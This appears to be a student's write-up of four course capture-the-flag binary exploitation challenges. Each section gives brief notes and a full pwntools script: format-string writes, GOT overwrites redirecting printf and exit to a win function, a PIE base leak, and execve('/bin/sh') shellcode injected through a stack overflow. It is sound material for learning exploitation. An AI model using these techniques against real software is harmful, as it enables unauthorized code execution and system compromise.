# meme

## General overview of problems faced

- Writing the correct characters that I want, especially when one of the characters are before the pervious one, like writing R but my current valu written so far is at T, so i need to understand how to wrap the value around. I used a modulus operation to wrap it by doing (target - previous) mod 0xff.
- Counting the stack offset to write to the correct address. I need to count how long my format string payload is and added that to where my payload starts showing up in the stack, which is at 8.
- I know i had to write only 4 bytes due to strncmp only comparing the first 4 bytes.

## Script/Command used

```python
from pwn import *

host = "6447.lol"
port = "4003"
local = "./meme"

# p = remote(host, port)
p = process(local)

p.recvuntil(b'at ')

ext = p.recvline().strip()
leak = int(ext, 16)

log.info(f"{ext}")
log.info(f"{leak}")


# 2tRi
# 3 * 11 + 12 = 45 ~ 48 bytes
stack_ptr = 8 + 6
fmt = f"%{0x32}c%{stack_ptr}$hhn"
fmt += f"%{0x74 - 0x32}c%{stack_ptr + 1}$hhn"
fmt += f"%{(0x52 - 0x74) & 0xff}c%{stack_ptr + 2}$hhn"
fmt += f"%{(0x69 - 0x52) & 0xff}c%{stack_ptr + 3}$hhn"
print(fmt)
payload = fmt.ljust(48).encode()
fmt_dest = p64(leak) + p64(leak + 1) + p64(leak + 2) + p64(leak + 3)
print(fmt_dest)
payload += fmt_dest
print(payload)

p.sendline(payload)

p.interactive()
```

# formatrix

## General overview of problems faced

- create a loop structure to find the where my payload starts showing up on the stack as it wasn't a value less than 20.
- understand what is got, and how i rewrite the a got's entry.
- I noticed that i only had two options to rewrite in the got's entry, which was printf and puts. Puts wasn't ideal because I would be stuck in an infinite loop due to win function also having a puts function in there.
- similar to meme ctf

## Script/Command used

```python
from pwn import *

host = "6447.lol"
port = "4001"
local = "./formatrix"

p = remote(host, port)
# p = process(local)

# context.log_level = "error"
# for i in range(140):
# 	p = process("./formatrix")

# 	p.sendlineafter(b"You say:", b'A' * 8 + f' %{i}$p'.encode())
# 	print(f'{i} ' + p.recvline().decode().strip())
# 	p.close()

WIN = 0x4011d6
PRINTF_GOT = 0x403580

stack_ptr = 133 + 11
fmt = f'%{0xd6}c%{stack_ptr}$hhn'
fmt += f'%{(0x11 - 0xd6) & 0xff}c%{stack_ptr + 1}$hhn'
fmt += f'%{(0x40 - 0x11) & 0xff}c%{stack_ptr + 2}$hhn'
fmt += f'%{(0x00 - 0x40) & 0xff}c%{stack_ptr + 3}$hhn'
fmt += f'%{stack_ptr + 4}$hhn'
fmt += f'%{stack_ptr + 5}$hhn'
fmt += f'%{stack_ptr + 6}$hhn'
fmt += f'%{stack_ptr + 7}$hhn'
print(fmt)
print(len(fmt))
payload = fmt.ljust(88).encode()
fmt_dest = p64(PRINTF_GOT) + p64(PRINTF_GOT + 1) + p64(PRINTF_GOT + 2) + p64(PRINTF_GOT + 3) + p64(PRINTF_GOT + 4) + p64(PRINTF_GOT + 5) + p64(PRINTF_GOT + 6) + p64(PRINTF_GOT + 7)
payload += fmt_dest
p.sendline(payload)

p.interactive()

```

# tetris

## General overview of problems faced

- understanding that pie and aslr is active, and how it makes hardcoding address impossible.
- Need to figure out how to get a leaked address, which should give me access to the correct address to use.
- noticed that there's no win function defined so, I used a shellcode exploit.
- noticed that the stack is executable, so doing a shellcode exploit was more reasonable.
- Once, I got the leaked address, which is the address for the buffer in main, I decided to shift it to the position of set_name's buffer, so i can buffer overflow the set_name's buffer and have set_name rip execute set_name's buffer that has the shellcode in there.

## Script/Command used

```python
from pwn import *

host = "6447.lol"
port = "4004"
local = "./tetris"

# p = remote(host, port)
p = process(local)
context.arch = "amd64"

p.sendline(b'p')
p.sendline(b'A' * 83)
print(len(b'A' * 83))

p.recvuntil(b'offset ')
ext = p.recvline().strip()
leak = int(ext, 16)
log.info(f"{hex(leak)}")

binsh = u64(b'/bin/sh\x00')
shellcode = asm(f"""
							mov rax, {binsh}
							push rax

							mov rax, 0x3b
							mov rdi, rsp
							mov rsi, 0
							mov rdx, 0
							syscall
""")
print(len(shellcode))
p.sendline(b's')
set_name_buffer = leak - 0x70

buffer_size = 0x30 + 8 # includes 8 bytes for RBP minus the additional 8 bytes for leak ptr.
payload = shellcode.ljust(buffer_size, b'\x90') + p64(set_name_buffer)
print(len(payload))
print((payload))
p.sendline(payload)

p.interactive()

```

# ftx

## General overview of problems faced

- (please give me partial marks even if i didn't manage to get the flag ;-;)
- my thought process:
  1.  put my handle as %81$p to get the leaked return address of run_game
  2.  go into the do_gamble route, to have it print my handle out (which should show the return address of run_game)
  3.  workout the base address from the run_game leak and run_game offset
  4.  Change my handle again by doing a fstring vuln that changes the EXIT_GOT entry to win_address
  5.  do the go_gamble route again to activate my fstring vuln
  6.  then finally, quit the game to execute to land into win function from the exit call
- I have learned how to extract the base address from an any function rip that is stores on the stack. I decided to use run_game's rip as I noticed the offset
  "0x226d" on the stack, so i extracted that and extracted the base_address from that.
- learning how to use python to extract a long list of options and implement fib function so that I can get all gambling session correct.
- noticing that a print() with only a single parameter that took in user' input is my where i can execute format string vuln as the codebase has lots of fluff, so deducing this early on save me lots of time in creating my exploit.

## Script/Command used

```python
from pwn import *

host = "6447.lol"
port = "4002"
local = "./ftx"

import math

def is_perfect_square(n):
    sqrt = int(math.sqrt(n))
    return sqrt * sqrt == n

def is_fibonacci(n):
    return is_perfect_square(5 * n * n + 4) or is_perfect_square(5 * n * n - 4)

# context.log_level = "error"
# for i in range(140):
# 	p = process("./ftx")
# 	p.sendline(f'AAAABBBB%{i}$p'.encode())
# 	p.sendline(b'g')
# 	p.sendline(b'1')
# 	p.recvuntil(b'out:\n')
# 	ext_list = p.recvuntil(b'$ ').replace(b'$ ', b'').split(b'\n')[0:5]
# 	numbers = [int(item.decode().split(') ')[1]) for item in ext_list]
# 	bad_choice = 0
# 	for index, num in enumerate(numbers):
# 			if not is_fibonacci(num):
# 					bad_choice = index + 1
# 					break
# 	p.sendline(f'{bad_choice}'.encode())
# 	print(f'{i} ' +p.recvuntil(b'!').decode().strip().split(' ')[-1].replace('!', ''))
# 	p.close()

# p = remote(host, port)
p = process(local)
win = 0x1219
exit_got = 0x4290
run_game_var_offset = 0x226d

# print(hex(win))
# print(hex(exit_got))

p.sendline(f'%81$p'.encode())
p.sendline(b'g')
p.sendline(b'1')
p.recvuntil(b'out:\n')
ext_list = p.recvuntil(b'$ ').replace(b'$ ', b'').split(b'\n')[0:5]
numbers = [int(item.decode().split(') ')[1]) for item in ext_list]
bad_choice = 0
for index, num in enumerate(numbers):
		if not is_fibonacci(num):
				bad_choice = index + 1
				break
p.sendline(f'{bad_choice}'.encode())
leak = p.recvuntil(b'!').decode().strip().split(' ')[-1].replace('!', '')
# print(f'{8} ' + leak)

leak_hex = int(leak, 16)
base_address = leak_hex - run_game_var_offset

# print(base_address)
print('base_address = ' + hex(base_address))
p.sendline(b'y')

# fmt string
p.sendline(b'c')
stack_ptr = 8 + 11
exit_got_addr = base_address + exit_got
win_address = p64(base_address + win)


fmt = f"%{win_address[0]}c%{stack_ptr}$hhn"
fmt += f"%{(win_address[1] - win_address[0]) & 0xff}c%{stack_ptr + 1}$hhn"
fmt += f"%{(win_address[2] - win_address[1]) & 0xff}c%{stack_ptr + 2}$hhn"
fmt += f"%{(win_address[3] - win_address[2]) & 0xff}c%{stack_ptr + 3}$hhn"
fmt += f"%{(win_address[4] - win_address[3]) & 0xff}c%{stack_ptr + 4}$hhn"
fmt += f"%{(win_address[5] - win_address[4]) & 0xff}c%{stack_ptr + 5}$hhn"
fmt += f"%{(win_address[6] - win_address[5]) & 0xff}c%{stack_ptr + 6}$hhn"
fmt += f"%{(win_address[7] - win_address[6]) & 0xff}c%{stack_ptr + 7}$hhn"
print('win_address = ' + hex(base_address + win))
print('exit_address = ' + hex(exit_got_addr))
print(hex((win_address[1] - win_address[0])))
print('fmt_string_payload = ' + fmt)
print(len(fmt))

fmt_length = len(fmt)
padded_size = 11 * 8
payload = fmt.ljust(padded_size).encode()

fmt_dest = b""
for i in range(8):
    fmt_dest += p64(exit_got_addr + i)
# print(fmt_dest)
payload += fmt_dest

# print(len(payload))
# print(payload)
p.sendline(payload)

p.sendline(b'g')
p.sendline(b'1')
p.recvuntil(b'out:\n')
ext_list = p.recvuntil(b'$ ').replace(b'$ ', b'').split(b'\n')[0:5]
numbers = [int(item.decode().split(') ')[1]) for item in ext_list]
bad_choice = 0
for index, num in enumerate(numbers):
		if not is_fibonacci(num):
				bad_choice = index + 1
				break

p.sendline(f'{bad_choice}'.encode())
p.sendline(b'y')
p.sendline(b'q')

p.interactive()
# p.close()

```
